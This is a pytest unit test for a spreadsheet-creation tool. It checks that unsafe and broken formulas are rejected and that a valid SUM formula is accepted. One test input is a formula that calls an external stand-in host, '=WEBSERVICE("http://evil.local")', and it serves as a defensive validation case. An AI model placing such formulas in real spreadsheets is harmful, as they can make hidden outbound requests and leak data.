"""Unit tests for packages/tools/xlsx_create/tool.py."""

from __future__ import annotations

from pathlib import Path

import pytest

from packages.contracts.common import new_task_id
from packages.contracts.errors import ErrorCode
from packages.tools.base import ToolContext
from packages.tools.xlsx_create import XlsxCreateArgs, XlsxCreateTool


@pytest.mark.asyncio
async def test_xlsx_create_catches_unsafe_and_broken_formulas(tmp_path: Path) -> None:
    tool = XlsxCreateTool()
    ctx = ToolContext(task_id=new_task_id(), workspace_dir=tmp_path)

    unsafe_args = XlsxCreateArgs.model_validate(
        {
            "path": "out/bad.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "S1",
                        "headers": ["Val"],
                        "rows": [['=WEBSERVICE("http://evil.local")']],
                    }
                ]
            },
        }
    )
    res_unsafe = await tool.run(unsafe_args, ctx)
    assert res_unsafe.ok is False
    assert res_unsafe.error is not None
    assert res_unsafe.error.code == ErrorCode.VALIDATION_ERROR

    broken_args = XlsxCreateArgs.model_validate(
        {
            "path": "out/broken.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "S1",
                        "headers": ["Val"],
                        "rows": [["#REF!"]],
                    }
                ]
            },
        }
    )
    res_broken = await tool.run(broken_args, ctx)
    assert res_broken.ok is False
    assert res_broken.error is not None
    assert "#REF!" in res_broken.error.message

    ok_args = XlsxCreateArgs.model_validate(
        {
            "path": "out/good.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "S1",
                        "headers": ["A", "B"],
                        "rows": [[10, "=SUM(A2:A2)"]],
                    }
                ]
            },
        }
    )
    res_ok = await tool.run(ok_args, ctx)
    assert res_ok.ok is True
    assert (tmp_path / "out/good.xlsx").is_file()
